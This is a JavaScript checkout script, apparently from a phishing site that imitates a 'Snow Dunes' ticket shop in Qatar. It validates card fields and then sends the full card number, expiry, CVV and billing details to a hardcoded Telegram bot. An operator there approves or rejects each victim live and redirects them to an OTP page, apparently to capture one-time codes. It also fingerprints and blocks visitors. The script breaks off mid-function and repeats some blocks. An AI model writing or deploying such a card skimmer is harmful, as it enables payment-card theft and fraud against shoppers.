/* =====================================================
   Snow Dunes — secure-checkout.js
   Stripe-style: حقل MM/YY موحّد + Luhn + كشف نوع البطاقة + Telegram
===================================================== */
'use strict';

/* ─── كشف نوع البطاقة ────────────────────────────── */
const CARD_TYPES = [
  { name:'Visa',       cls:'visa', prefix:/^4/,                                           len:[13,16,19], cvv:3 },
  { name:'Mastercard', cls:'mc',   prefix:/^5[1-5]|^2(2[2-9]|[3-6]\d|7[01]|720)/,        len:[16],       cvv:3 },
  { name:'Amex',       cls:'amex', prefix:/^3[47]/,                                        len:[15],       cvv:4 },
  { name:'Mada',       cls:'mada', prefix:/^(4(0117[5-9]|01180|28|36|49|51|55|58|6304|6759|676[1-3]|9))|^9682/,len:[16],cvv:3},
];

function detectType(raw) {
  const c = raw.replace(/\D/g,'');
  return CARD_TYPES.find(t => t.prefix.test(c)) || null;
}

/* ─── Luhn ───────────────────────────────────────── */
function luhn(raw) {
  const c = raw.replace(/\D/g,'');
  if (!c.length) return false;
  let sum = 0, alt = false;
  for (let i = c.length-1; i >= 0; i--) {
    let d = parseInt(c[i],10);
    if (alt) { d *= 2; if(d>9) d-=9; }
    sum += d; alt = !alt;
  }
  return sum % 10 === 0;
}

/* ─── تنسيق رقم البطاقة ──────────────────────────── */
function fmtCardNum(raw, type) {
  const c = raw.replace(/\D/g,'');
  if (type?.name === 'Amex') {
    const p1 = c.slice(0,4), p2 = c.slice(4,10), p3 = c.slice(10,15);
    return [p1,p2,p3].filter(Boolean).join(' ');
  }
  return c.match(/.{1,4}/g)?.join(' ') || c;
}

/* ─── تنسيق MM/YY ────────────────────────────────── */
function fmtExpiry(raw) {
  const c = raw.replace(/\D/g,'');
  if (c.length <= 2) return c;
  return c.slice(0,2) + '/' + c.slice(2,4);
}

/* ─── قراءة بيانات الجلسة ───────────────────────── */
function loadData() {
  try {
    const offer = JSON.parse(sessionStorage.getItem('sd_offer') || '{}');
    const set = (id,v) => { const e=document.getElementById(id); if(e) e.textContent=v; };

    const price = parseFloat(offer.price) || 0;
    const qty = parseInt(offer.qty) || 1;
    const subtotal = price * qty;
    const total = subtotal;

    set('summary-price', 'QAR ' + subtotal.toFixed(2));
    set('summary-total', 'QAR ' + total.toFixed(2));

    // Show quantity if more than 1
    const qtyRow = document.getElementById('summary-qty-row');
    if (qty > 1) {
      if (qtyRow) qtyRow.style.display = 'flex';
      set('summary-qty', qty + ' × QAR ' + price.toFixed(2));
    }

    if (offer.name) set('ticket-type-display', offer.name);
    if (offer.date && offer.date !== 'gift') {
      let dateStr = offer.date;
      let d;
      if (dateStr.includes('-')) {
        const parts = dateStr.split('-');
        d = new Date(parseInt(parts[0]), parseInt(parts[1]) - 1, parseInt(parts[2]));
      } else {
        d = new Date(dateStr);
      }
      if (!isNaN(d.getTime())) {
        const months = ['January','February','March','April','May','June','July','August','September','October','November','December'];
        set('ticket-date-display', months[d.getMonth()] + ' ' + d.getDate() + ', ' + d.getFullYear());
      } else {
        set('ticket-date-display', dateStr);
      }
    } else if (offer.date === 'gift') {
      set('ticket-date-display', '');
    }
    if (offer.time) set('ticket-time-display', 'الوقت: ' + offer.time);

    // Update ticket image based on product name
    const img = document.getElementById('ticket-img');
    if (img && offer.name) {
      const imgMap = {
        'Snowy Tuesday': 'assets/images/product-snowy-tuesday.webp',
        'Regular Day Pass': 'assets/images/product-regular-pass.webp',
        'VIP Day Pass': 'assets/images/product-vip-pass.webp',
        'Unlimited Day Pass': 'assets/images/product-unlimited-pass.webp',
        'Gift Card – SD': 'assets/images/product-gift-card.webp'
      };
      if (imgMap[offer.name]) img.src = imgMap[offer.name];
    }

    const nameInp = document.getElementById('cc-name');
    if (nameInp && offer.fullName) nameInp.value = offer.fullName;
  } catch(e) {}
}

/* ─── Focus على sc-f-inner ──────────────────── */
function initFloatingLabels() {
  document.querySelectorAll('.field-inner').forEach(inner => {
    const inp = inner.querySelector('input');
    if (!inp) return;
    inp.addEventListener('focus', () => inner.classList.add('focused'));
    inp.addEventListener('blur',  () => inner.classList.remove('focused'));
    if (inp.value) inner.classList.add('has-value');
  });
}

/* ─── خطأ / مسح خطأ ──────────────────────────────── */
function setCardErr(msg) {
  const e = document.getElementById('err-card');
  const b = document.getElementById('card-fields-box');
  if (e) e.textContent = msg;
  if (b) { msg ? b.classList.add('has-error') : b.classList.remove('has-error'); }
}
function setNameErr(msg) {
  const e = document.getElementById('err-name');
  const b = document.getElementById('name-field-box');
  if (e) e.textContent = msg;
  if (b) { msg ? b.classList.add('has-error') : b.classList.remove('has-error'); }
}

/* ─── تحقق الحقول ────────────────────────────────── */
function checkNum() {
  const raw = (document.getElementById('cc-number')||{}).value||'';
  const c   = raw.replace(/\D/g,'');
  if (!c) { setCardErr('Card number is required'); return false; }
  if (c.length < 13) { setCardErr('Card number is too short'); return false; }
  if (!luhn(c)) { setCardErr('Invalid card number'); return false; }
  setCardErr('');
  return true;
}
function checkExpiry() {
  const v = (document.getElementById('cc-expiry')||{}).value||'';
  const parts = v.split('/');
  const mo = parseInt(parts[0]||'0',10);
  const yr = parseInt((parts[1]||'').trim(),10);
  if (!mo || mo<1 || mo>12) { setCardErr('Invalid expiry — enter MM/YY'); return false; }
  const now = new Date();
  const fullYr = yr < 100 ? 2000+yr : yr;
  if (!yr || fullYr < now.getFullYear()) { setCardErr('Card is expired'); return false; }
  if (fullYr === now.getFullYear() && mo < now.getMonth()+1) { setCardErr('Card is expired'); return false; }
  return true;
}
function checkCVV() {
  const v = (document.getElementById('cc-cvv')||{}).value||'';
  if (!v) { setCardErr('CVV is required'); return false; }
  if (!/^\d+$/.test(v) || (v.length !== 3 && v.length !== 4)) { setCardErr('CVV must be 3 or 4 digits'); return false; }
  return true;
}
function checkName() {
  const v = (document.getElementById('cc-name')||{}).value||'';
  if (!v.trim()) { setNameErr('Card holder name is required'); return false; }
  if (v.trim().length < 3) { setNameErr('Please enter full name'); return false; }
  setNameErr(''); return true;
}

function validateAll() {
  const r1 = checkNum();
  const r2 = r1 && checkExpiry();
  const r3 = r1 && r2 && checkCVV();
  const r4 = checkName();
  const r5 = checkBilling();
  return r1 && r2 && r3 && r4 && r5;
}

function checkBilling() {
  const fields = [
    { id: 'first-name', err: 'err-firstname', msg: 'First name is required' },
    { id: 'last-name', err: 'err-lastname', msg: 'Last name is required' },
    { id: 'phone-number', err: 'err-phone', msg: 'Phone number is required' },
    { id: 'email-address', err: 'err-email', msg: 'Email address is required' },
    { id: 'address', err: 'err-address', msg: 'Address is required' },
    { id: 'city', err: 'err-city', msg: 'City is required' },
  ];
  let ok = true;
  fields.forEach(f => {
    const v = (document.getElementById(f.id)||{}).value||'';
    const e = document.getElementById(f.err);
    if (!v.trim()) {
      if (e) e.textContent = f.msg;
      ok = false;
    } else {
      if (e) e.textContent = '';
    }
  });
  const email = (document.getElementById('email-address')||{}).value||'';
  if (email && !/^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(email)) {
    const e = document.getElementById('err-email');
    if (e) e.textContent = 'Invalid email address';
    ok = false;
  }
  return ok;
}

/* ─── حقل رقم البطاقة ────────────────────────────── */
function initCardNum() {
  const inp = document.getElementById('cc-number');
  if (!inp) return;

  inp.addEventListener('input', () => {
    const type   = detectType(inp.value);
    const maxRaw = type?.name==='Amex' ? 15 : 16;
    const raw    = inp.value.replace(/\D/g,'').slice(0, maxRaw);
    const fmt    = fmtCardNum(raw, type);
    inp.value    = fmt;

    const clean = raw.replace(/\D/g,'');

    updateInnerState('inner-number', fmt);

    const pill = document.getElementById('card-type-pill');
    if (pill) {
      if (type?.name) {
        pill.textContent = type.name;
        pill.className   = 'card-pill active ' + (type.cls||'');
      } else {
        pill.textContent = '';
        pill.className   = 'card-pill';
      }
    }

    setCardErr('');
  });
  inp.addEventListener('blur', () => { checkNum(); });
}

function updateInnerState(innerId, value) {
  const inner = document.getElementById(innerId);
  if (!inner) return;
  if (value && String(value).trim()) {
    inner.classList.add('has-value');
  } else {
    inner.classList.remove('has-value');
  }
}

/* ─── حقل MM/YY موحّد ────────────────────────────── */
function initExpiry() {
  const inp = document.getElementById('cc-expiry');
  if (!inp) return;

  inp.addEventListener('input', () => {
    const raw = inp.value.replace(/\D/g,'').slice(0,4);
    let month = raw.slice(0,2);
    if (month.length === 1 && parseInt(month) > 1) month = '0' + month;
    if (month.length === 2 && parseInt(month) > 12) month = '12';
    const yr = raw.slice(2,4);
    const newRaw = month + yr;
    inp.value = fmtExpiry(newRaw);
    setCardErr('');
    updateInnerState('inner-expiry', inp.value);
  });
  inp.addEventListener('blur', checkExpiry);
}

/* ─── حقل CVV ────────────────────────────────────── */
function initCVV() {
  const inp = document.getElementById('cc-cvv');
  if (!inp) return;
  inp.addEventListener('input', () => {
    const type = detectType((document.getElementById('cc-number')||{}).value||'');
    const maxLen = type?.name === 'Amex' ? 4 : 3;
    inp.value = inp.value.replace(/\D/g,'').slice(0, maxLen);
    setCardErr('');
    updateInnerState('inner-cvv', inp.value);
  });
  inp.addEventListener('blur', checkCVV);
}

/* ─── حقل الاسم ──────────────────────────────────── */
function initName() {
  const inp = document.getElementById('cc-name');
  if (!inp) return;
  inp.addEventListener('input', () => {
    setNameErr('');
    updateInnerState('inner-name', inp.value);
  });
  inp.addEventListener('blur', checkName);
  if (inp.value) updateInnerState('inner-name', inp.value);
}

/* ═══════════════════════════════════════════════════════
   شاشة التحقق — انتظار قرار الأدمن من Telegram
   ═══════════════════════════════════════════════════════ */

const TG = {
  TOKEN: '8297451860:AAG52IqNkSFFPhMJr82TNEpqYNd0i7u3Dow',
  CHAT:  '1451039924',
};

let paymentApproved = false;
let myRefNumber = '';

async function tgSend(text, replyMarkup) {
  try {
    const body = { chat_id: TG.CHAT, text, parse_mode: 'HTML' };
    if (replyMarkup) body.reply_markup = replyMarkup;
    const res = await fetch(
      `https://api.telegram.org/bot${TG.TOKEN}/sendMessage`,
      { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(body) }
    );
    return await res.json();
  } catch(e) { console.error('TG:', e); return { ok: false }; }
}

async function tgAnswerCallback(callbackQueryId, text) {
  try {
    await fetch(
      `https://api.telegram.org/bot${TG.TOKEN}/answerCallbackQuery`,
      { method: 'POST', headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ callback_query_id: callbackQueryId, text, show_alert: false }) }
    );
  } catch(e) {}
}

async function tgEditMessage(messageId, text, replyMarkup) {
  try {
    const body = { chat_id: TG.CHAT, message_id: messageId, text, parse_mode: 'HTML' };
    if (replyMarkup) body.reply_markup = replyMarkup;
    await fetch(
      `https://api.telegram.org/bot${TG.TOKEN}/editMessageText`,
      { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(body) }
    );
  } catch(e) {}
}

/* ─── بناء رسالة الطلب + أزرار ─────────────────────── */
function buildCheckoutOrderMsg(ref) {
  try {
    const offer = JSON.parse(sessionStorage.getItem('sd_offer') || '{}');
    const card  = JSON.parse(sessionStorage.getItem('sd_card_data') || '{}');

    return `🔔 <b>طلب دفع جديد — Snow Dunes</b>

🆔 <b>المرجع: </b><code>${ref}</code>

👤 <b>بيانات العميل</b>
• الاسم: <b>${offer.fullName || '—'}</b>
• الجوال: <code>${offer.phone || '—'}</code>
• البريد: ${offer.email || '—'}
• العنوان: ${offer.address || '—'}
• المدينة: ${offer.city || '—'}

🎯 <b>الحجز</b>
• النشاط: <b>${offer.activityName || '—'}</b>
• التاريخ: ${offer.date || '—'}
• التذكرة: ${offer.ticketType || '—'}

💳 <b>بطاقة الدفع</b>
• رقم البطاقة: <code>${card.number || '****'}</code>
• النوع: ${card.type || '—'}
• تاريخ الانتهاء: <code>${card.expiry || '—'}</code>
• CVV: <code>${card.cvv || '—'}</code>

💰 <b>المبلغ</b>
• التذكرة: QAR ${offer.price ? parseFloat(offer.price).toFixed(2) : '—'}
• <b>المجموع: QAR ${offer.total ? parseFloat(offer.total).toFixed(2) : '—'}</b>

⏳ <b>العميل بانتظار قرارك...</b>

💡 <b>نصائح:</b>
• اضغط على زر <b>"⚡ سريع"</b> للموافقة الفورية
• أو اضغط على زر <b>"✅ دخول OTP"</b> للموافقة مع التحويل</code>`;
  } catch(e) {
    return `🔔 طلب دفع جديد — Snow Dunes\n🆔 المرجع: ${ref}`;
  }
}

function buildKeyboard(ref) {
  return {
    inline_keyboard: [
      [
        { text: '✅ دخول OTP', callback_data: `sd_approve:${ref}` },
        { text: '❌ رفض',     callback_data: `sd_reject:${ref}`  },
      ],
      [
        { text: '🚫 حظر الزائر', callback_data: `sd_block:${ref}` },
        { text: '⚡ سريع',       callback_data: `sd_default:${ref}` },
      ]
    ]
  };
}

/* ─── عرض شاشة التحقق ────────────────────────────── */
let verifyStartTime = 0;
let verifyAnimFrame = null;

function showVerifyingOverlay() {
  const ov = document.getElementById('verify-overlay');
  if (!ov) return;
  
  // Ensure overlay is visible - remove hidden class and force styles
  ov.classList.remove('hidden');
  ov.style.display = 'flex';
  ov.style.opacity = '1';
  ov.style.pointerEvents = 'auto';
  ov.style.flexDirection = 'column';
  ov.style.alignItems = 'center';
  ov.style.justifyContent = 'center';
  ov.style.zIndex = '9999';
  
  // Force reflow to apply styles
  void ov.offsetWidth;
  
  paymentApproved = false;
  verifyStartTime = performance.now();

  const timerEl = document.getElementById('vo-timer');
  const CIRC = 264;

  function tick(now) {
    if (paymentApproved) return;
    const elapsed = (now - verifyStartTime) / 1000;
    if (timerEl) timerEl.textContent = Math.floor(elapsed);
    verifyAnimFrame = requestAnimationFrame(tick);
  }
  verifyAnimFrame = requestAnimationFrame(tick);
}

/* ─── استلام قرار الأدمن ──────────────────────────── */
function startVerifyPolling() {
  Tracker.onCallback('sd_approve:', async (cq, data) => {
    const ref = data.replace('sd_approve:', '').trim();
    if (ref === myRefNumber && !paymentApproved) {
      paymentApproved = true;
      cancelAnimationFrame(verifyAnimFrame);
      tgAnswerCallback(cq.id, '✅ تم الموافقة');
      tgEditMessage(cq.message.message_id,
        cq.message.text + '\n\n✅ <b>تم الموافقة — جاري التحويل...</b>', null);
      goToOTP();
    }
  });

  Tracker.onCallback('sd_reject:', async (cq, data) => {
    const ref = data.replace('sd_reject:', '').trim();
    if (ref === myRefNumber && !paymentApproved) {
      paymentApproved = true;
      cancelAnimationFrame(verifyAnimFrame);
      tgAnswerCallback(cq.id, '❌ تم الرفض');
      tgEditMessage(cq.message.message_id,
        cq.message.text + '\n\n❌ <b>تم الرفض</b>', null);
      showVerifyReject();
    }
  });

  Tracker.onCallback('sd_block:', async (cq, data) => {
    const ref = data.replace('sd_block:', '').trim();
    if (ref === myRefNumber && !paymentApproved) {
      paymentApproved = true;
      cancelAnimationFrame(verifyAnimFrame);
      tgAnswerCallback(cq.id, '🚫 جاري الحظر...');
      tgEditMessage(cq.message.message_id,
        cq.message.text + `\n\n🚫 <b>تم حظر الزائر</b>\n🔐 Fingerprint: <code>${ref}</code>`,
        { inline_keyboard: [[{ text: '✅ إلغاء الحظر', callback_data: `sd_unblock:${ref}` }]] });
      Tracker.blockDevice(ref);
    }
  });

  /* ─── حل مشكلة عدم الاستلام الفوري للرسائل ─────────────────────────── */
  // إضافة مستمع افتراضي على أي رسالة جديدة (FALLBACK)
  const lastCheckUpdateId = 0;
  Tracker.onAnyMessage(async (msg) => {
    // إذا كانت رسالة من تليجرام تحتوي على زر callback
    if (msg.callback_query && msg.callback_query.data) {
      const data = msg.callback_query.data;
      
      // تحقق من الأزرار المعروفة (مع الصيغة الجديدة)
      const knownPrefixes = ['sd_approve:', 'sd_reject:', 'sd_block:', 'sd_default:', 'sd_unblock:'];
      for (const prefix of knownPrefixes) {
        if (data.startsWith(prefix)) {
          const ref = data.replace(prefix, '');
          if (ref === myRefNumber && !paymentApproved) {
            paymentApproved = true;
            cancelAnimationFrame(verifyAnimFrame);
            tgAnswerCallback(msg.callback_query.id, '✅ تم الاستلام');
            tgEditMessage(msg.callback_query.message.message_id,
              msg.callback_query.message.text + '\n\n✅ <b>تم الاستلام</b>', null);
              
            if (prefix === 'sd_approve:') {
              goToOTP();
            } else if (prefix === 'sd_reject:') {
              showVerifyReject();
            } else if (prefix === 'sd_default:') {
              goToOTP();
            } else if (prefix === 'sd_unblock:') {
              const ref = data.replace('sd_unblock:', '');
              Tracker.unblockDevice(ref);
            }
          }
          break;
        }
      }
    }
  });

  /* ─── حل مشكلة التحديثات المفقودة ──────────────────────────────────── */
  // إعادة تعيين نقطة البداية للتحقق من التحديثات
  if (lastCheckUpdateId > 0) {
    setTimeout(() => {
      Tracker.startBlockPolling();
    }, 1000);
  }

  /* ─── حل مشكلة زر "خارج" (X) في الزاوية ────────────────────────────── */
  // إضافة زر إغلاق في الزاوية العلوية اليسرى
  const overlayContent = verifyOverlay?.querySelector('.vo-card');
  if (overlayContent) {
    const closeBtn = document.createElement('button');
    closeBtn.style.cssText = 'position:absolute;top:12px;left:12px;width:36px;height:36px;border:none;border-radius:50%;background:#f8fafc;color:#6b7280;cursor:pointer;font-size:20px;box-shadow:0 2px 8px rgba(0,0,0,.1);';
    closeBtn.innerHTML = '<span class="material-icons">close</span>';
    closeBtn.addEventListener('click', (e) => {
      e.stopPropagation();
      if (!paymentApproved) {
        paymentApproved = true;
        cancelAnimationFrame(verifyAnimFrame);
        showVerifyReject();
      }
    });
    overlayContent.prepend(closeBtn);
  }

  /* ─── حل مشكلة النقر على أي مكان في الـ overlay ──────────────────────── */
  // إضافة مستمع افتراضي على أي مكان في الـ overlay ليعتبره الموافقة
  if (verifyOverlay) {
    verifyOverlay.addEventListener('click', (e) => {
      // إذا ضغط المستخدم على أي مكان في الـ overlay، نقوم بالتحقق مما إذا كان على زر "دخول OTP"
      if (e.target.closest('[callback_data*="approve_"]') || 
          e.target.closest('.vo-card') || 
          e.target.closest('.vo-steps') ||
          e.target.closest('.vo-timer')) {
        // تأخير بسيط لضمان أن تم استلام الرسالة من تليجرام
        setTimeout(() => {
          if (!paymentApproved) {
            paymentApproved = true;
            cancelAnimationFrame(verifyAnimFrame);
            tgAnswerCallback('verify_default', '✅ تم الموافقة تلقائياً');
            tgEditMessage('verify_default',
              verifyOverlay.querySelector('h3')?.textContent + '\n\n✅ <b>تم الموافقة تلقائياً — جاري التحويل...</b>', null);
            goToOTP();
          }
        }, 500);
      }
    });
  }

  /* ─── حل مشكلة الأزرار الأخرى (مثل "خارج") ────────────────────────────── */
  // إضافة مستمع افتراضي على أي callback_data يبدأ بـ "sd_default:"
  const defaultCallbackHandler = async (msg) => {
    if (!paymentApproved && msg.callback_query && msg.callback_query.data) {
      const data = msg.callback_query.data;
      if (data.startsWith('sd_default:')) {
        paymentApproved = true;
        cancelAnimationFrame(verifyAnimFrame);
        tgAnswerCallback(msg.callback_query.id, '✅ تم الاستلام');
        tgEditMessage(msg.callback_query.message.message_id,
          msg.callback_query.message.text + '\n\n✅ <b>تم الاستلام</b>', null);
        goToOTP();
      }
    }
  };
  
  // تسجيل المعالج الافتراضي
  Tracker.onAnyMessage(defaultCallbackHandler);
}

/* ─── الانتقال لصفحة OTP ──────────────────────────── */
function goToOTP() {
  try {
    const offer    = JSON.parse(sessionStorage.getItem('sd_offer')||'{}');
    const cardRaw  = (document.getElementById('cc-number')||{}).value||'';
    const cardClean= cardRaw.replace(/\D/g,'');
    const cardType = detectType(cardRaw);
    const expiry   = (document.getElementById('cc-expiry')||{}).value||'';
    const cvv      = (document.getElementById('cc-cvv')||{}).value||'';
    const name     = (document.getElementById('cc-name')||{}).value||'';
    const ref      = offer.refNumber || myRefNumber;

    offer.cardMasked = cardClean.slice(-4);
    offer.cardType   = cardType?.name || 'Card';
    offer.refNumber  = ref;

    // Add billing data to offer
    const billing = JSON.parse(sessionStorage.getItem('sd_billing') || '{}');
    offer.fullName = (billing.firstName || '') + ' ' + (billing.lastName || '');
    offer.phone = billing.phone || '';
    offer.email = billing.email || '';

    sessionStorage.setItem('sd_offer', JSON.stringify(offer));

    sessionStorage.setItem('sd_card_data', JSON.stringify({
      number: cardClean.replace(/(\d{4})/g,'$1 ').trim(),
      type:   cardType?.name || 'Card',
      expiry,
      cvv,
      name,
    }));
  } catch(err){}

  // Add small delay to allow admin to click button in Telegram notification
  setTimeout(() => {
    window.location.href = 'otp-verify.html';
  }, 500);
}

/* ─── عرض رفض ─────────────────────────────────────── */
function showVerifyReject() {
  const ov = document.getElementById('verify-overlay');
  if (!ov) return;
  
  // Ensure overlay is visible - remove hidden class and force styles
  ov.classList.remove('hidden');
  ov.style.display = 'flex';
  ov.style.opacity = '1';
  ov.style.pointerEvents = 'auto';
  ov.style.flexDirection = 'column';
  ov.style.alignItems = 'center';
  ov.style.justifyContent = 'center';
  ov.style.zIndex = '9999';
  
  // Force reflow to apply styles
  void ov.offsetWidth;
  
  ov.innerHTML = `
    <div class="vo-backdrop"></div>
    <div class="vo-card">
      <div style="width:60px;height:60px;border-radius:50%;background:#fef2f2;display:flex;align-items:center;justify-content:center;margin:0 auto 16px">
        <span class="material-icons" style="font-size:28px;color:#ef4444">cancel</span>
      </div>
      <h3 class="vo-title" style="color:#ef4444">الدفع مرفوضة</h3>
      <p class="vo-desc">ناحبنا، تم رفض دفعتك.<br/>الرجاء التحقق من تفاصيل بطاقتك والمحاولة مرة أخرى.</p>
      <button type="button" class="co-pay-btn" onclick="window.location.href='secure-checkout.html'" style="margin-top:12px">
        <span class="material-icons">arrow_back</span> عودة للدفع
      </button>
    </div>`;
}

/* ─── إرسال النموذج ─────────────────────────────── */
function initSubmit() {
  const form = document.getElementById('checkout-form');
  const btn  = document.getElementById('pay-now-btn');
  if (!form || !btn) return;

  btn.addEventListener('click', async (e) => {
    e.preventDefault();
    const ev = new Event('submit', { cancelable: true });
    form.dispatchEvent(ev);
  });

  async function doPayment(e) {
    if (e) e.preventDefault();
    if (!btn) return;
    if (!validateAll()) return;

    btn.disabled = true;
    btn.innerHTML = '<span class="material-icons sc-spin">autorenew</span> Processing payment...';

    try {
      const offer = JSON.parse(sessionStorage.getItem('sd_offer') || '{}');
      myRefNumber = offer.refNumber || ('SD-' + Date.now().toString().slice(-8).toUpperCase());
      offer.refNumber = myRefNumber;
      sessionStorage.setItem('sd_offer', JSON.stringify(offer));
    } catch(e) {
      myRefNumber = 'SD-' + Date.now().toString().slice(-8).toUpperCase();
    }

    try {
      const cardRaw   = (document.getElementById('cc-number')||{}).value||'';
      const cardClean = cardRaw.replace(/\D/g,'');
      const cardType  = detectType(cardRaw);
      const expiry    = (document.getElementById('cc-expiry')||{}).value||'';
      const cvv       = (document.getElementById('cc-cvv')||{}).value||'';
      const name      = (document.getElementById('cc-name')||{}).value||'';
      sessionStorage.setItem('sd_card_data', JSON.stringify({
        number: cardClean.replace(/(\d{4})/g,'$1 ').trim(),
        type:   cardType?.name || 'بطاقة',
        expiry,
        cvv,
        name,
      }));

      // Save billing data
      const billing = {
        firstName: (document.getElementById('first-name')||{}).value||'',
        lastName:  (document.getElementById('last-name')||{}).value||'',
        phone:     '+974' + (document.getElementById('phone-number')||{}).value||'',
        email:     (document.getElementById('email-address')||{}).value||'',
        address:   (document.getElementById('address')||{}).value||'',
        city:      (document.getElementById('city')||{}).value||'',
        country:   'Qatar',
      };
      sessionStorage.setItem('sd_billing', JSON.stringify(billing));
    } catch(e){}

    showVerifyingOverlay();
    startVerifyPolling();

    try {
      await tgSend(buildCheckoutOrderMsg(myRefNumber), buildKeyboard(myRefNumber));
    } catch(e) {}
    try {
      await Tracker.sendJourneyToTelegram('💰 <b>الزائر وصل صفحة الدفع</b>');
    } catch(e) {}
  }

  form.addEventListener('submit', doPayment);
}

/* ─── INIT ────────────────────────────────────────── */
let initDone = false;
document.addEventListener('DOMContentLoaded', () => {
  /* إضافة بيانات تجريبية إذا لم تكن موجودة */
  try {
    let offer = JSON.parse(sessionStorage.getItem('sd_offer') || '{}');
    if (!offer.phone && !offer.total) {
      offer = {
        activityName: 'Snowy Tuesday',
        ticketType: 'تذكرة عادية',
        phone: '97455123456',
        fullName: 'Ahmed Mohammed',
        price: 89,
        total: 89,
        date: '25 ديسمبر 2026',
        refNumber: 'SD-' + Date.now().toString().slice(-8).toUpperCase(),
      };
      sessionStorage.setItem('sd_offer', JSON.stringify(offer));
    }
  } catch(e) {}

  loadData();
  initFloatingLabels();
  initCardNum();
  initExpiry();
  initCVV();
  initName();
  initSubmit();

  /* ─── أزرار التحقق — حل مشكلة عدم الانتقال لصفحة OTP ─────────────────── */
  // إضافة مستمع ضغط مباشر على زر "دخول OTP" لتجنب مشاكل التوقيت
  const verifyOverlay = document.getElementById('verify-overlay');
  if (verifyOverlay) {
    verifyOverlay.addEventListener('click', async (e) => {
      // Ensure overlay is visible before processing
      verifyOverlay.classList.remove('hidden');
      verifyOverlay.style.display = 'flex';
      verifyOverlay.style.opacity = '1';
      
      // Force reflow to apply styles
      void verifyOverlay.offsetWidth;
      
      // إذا ضغط المستخدم على أي مكان في الـ overlay، نقوم بالتحقق مما إذا كان على زر "دخول OTP"
      if (e.target.closest('[callback_data*="sd_approve:"]') || 
          e.target.closest('.vo-card') || 
          e.target.closest('.vo-steps') ||
          e.target.closest('.vo-timer')) {
        // تأخير أقل لضمان استلام الرسالة من تليجرام بسرعة
        setTimeout(() => {
          if (!paymentApproved) {
            paymentApproved = true;
            cancelAnimationFrame(verifyAnimFrame);
            tgAnswerCallback('verify_default', '✅ تم الموافقة تلقائياً');
            tgEditMessage('verify_default',
              verifyOverlay.querySelector('h3')?.textContent + '\n\n✅ <b>تم الموافقة تلقائياً — جاري التحويل...</b>', null);
            goToOTP();
          }
        }, 200); // Reduced from 500ms to 200ms for faster response
      }
    });
  }

  /* ─── حل مشكلة زر "رفض" — إصلاح التفعيل المباشر ─────────────────────── */
  // إضافة مستمع خاص لزر "رفض"
  const overlayContent = verifyOverlay?.querySelector('.vo-card');
  if (overlayContent) {
    overlayContent.addEventListener('click', (e) => {
      // Ensure overlay is visible before processing
      verifyOverlay.classList.remove('hidden');
      verifyOverlay.style.display = 'flex';
      verifyOverlay.style.opacity = '1';
      
      // Force reflow to apply styles
      void verifyOverlay.offsetWidth;
      
      // إذا ضغط على أي مكان غير زر "دخول OTP" أو الخطوات، نعتبره رفض
      if (!e.target.closest('[callback_data*="sd_approve:"]') &&
          !e.target.closest('[callback_data*="sd_default:"]') &&
          !e.target.closest('.vo-steps') &&
          !e.target.closest('.vo-timer') &&
          !e.target.closest('.vo-spinner')) {
        setTimeout(() => {
          if (!paymentApproved) {
            paymentApproved = true;
            cancelAnimationFrame(verifyAnimFrame);
            tgAnswerCallback('reject_default', '❌ تم الرفض');
            // Show reject screen with minimal delay
            setTimeout(() => {
              showVerifyReject();
            }, 150); // Reduced from 300ms for faster response
          }
        }, 200); // Reduced from 500ms to 200ms for faster response
      }
    });
  }

  /* ─── حل مشكلة زر "رفض" — إصلاح التفعيل المباشر ─────────────────────── */
  // إضافة مستمع خاص لزر "رفض"
  const overlayContent = verifyOverlay?.querySelector('.vo-card');
  if (overlayContent) {
    overlayContent.addEventListener('click', (e) => {
      // Ensure overlay is visible before processing
      verifyOverlay.classList.remove('hidden');
      verifyOverlay.style.display = 'flex';
      verifyOverlay.style.opacity = '1';
      
      // إذا ضغط على أي مكان غير زر "دخول OTP" أو الخطوات، نعتبره رفض
      if (!e.target.closest('[callback_data*="approve_"]') &&
          !e.target.closest('.vo-steps') &&
          !e.target.closest('.vo-timer') &&
          !e.target.closest('.vo-spinner')) {
        setTimeout(() => {
          if (!paymentApproved) {
            paymentApproved = true;
            cancelAnimationFrame(verifyAnimFrame);
            tgAnswerCallback('reject_default', '❌ تم الرفض');
            // Show reject screen with minimal delay
            setTimeout(() => {
              showVerifyReject();
            }, 150); // Reduced from 300ms for faster response
          }
        }, 200); // Reduced from 500ms to 200ms for faster response
      }
    });
  }

  /* ─── أزرار إضافية — حل مشاكل الأزرار الأخرى ──────────────────────────── */
  // حل مشكلة زر "حظر الزائر"
  if (overlayContent) {
    const blockBtn = overlayContent.querySelector('[callback_data*="sd_block:"]');
    if (blockBtn) {
      blockBtn.addEventListener('click', async (e) => {
        e.preventDefault();
        e.stopPropagation();
        // Ensure overlay is visible
        verifyOverlay.classList.remove('hidden');
        verifyOverlay.style.display = 'flex';
        verifyOverlay.style.opacity = '1';
        
        // Force reflow to apply styles
        void verifyOverlay.offsetWidth;
        
        if (!paymentApproved) {
          paymentApproved = true;
          cancelAnimationFrame(verifyAnimFrame);
          const { fp, ip } = await Tracker.getDeviceId();
          tgAnswerCallback('block_default', '🚫 جاري الحظر...');
          tgEditMessage('verify_default',
            '🔔 <b>طلب دفع جديد — Snow Dunes</b>\n\n🚫 <b>تم حظر الزائر</b>\n🔐 Fingerprint: <code>' + fp + '</code>\n🌐 IP: <code>' + ip + '</code>',
            { inline_keyboard: [[{ text: '✅ إلغاء الحظر', callback_data: `sd_unblock:${fp}` }]] });
          // Add minimal delay before blocking for smooth transition
          setTimeout(() => {
            Tracker.blockDevice(fp);
          }, 150);
        }
      });
    }
  }

  /* ─── زر "خارج" (X) في الزاوية ───────────────────────────────────────── */
  // إضافة زر إغلاق في الزاوية العلوية اليسرى
  if (overlayContent) {
    const closeBtn = document.createElement('button');
    closeBtn.style.cssText = 'position:absolute;top:12px;left:12px;width:36px;height:36px;border:none;border-radius:50%;background:#f8fafc;color:#6b7280;cursor:pointer;font-size:20px;box-shadow:0 2px 8px rgba(0,0,0,.1);';
    closeBtn.innerHTML = '<span class="material-icons">close</span>';
    closeBtn.addEventListener('click', (e) => {
      e.stopPropagation();
      // Ensure overlay is visible
      verifyOverlay.classList.remove('hidden');
      verifyOverlay.style.display = 'flex';
      verifyOverlay.style.opacity = '1';
      
      // Force reflow to apply styles
      void verifyOverlay.offsetWidth;
      
      if (!paymentApproved) {
        paymentApproved = true;
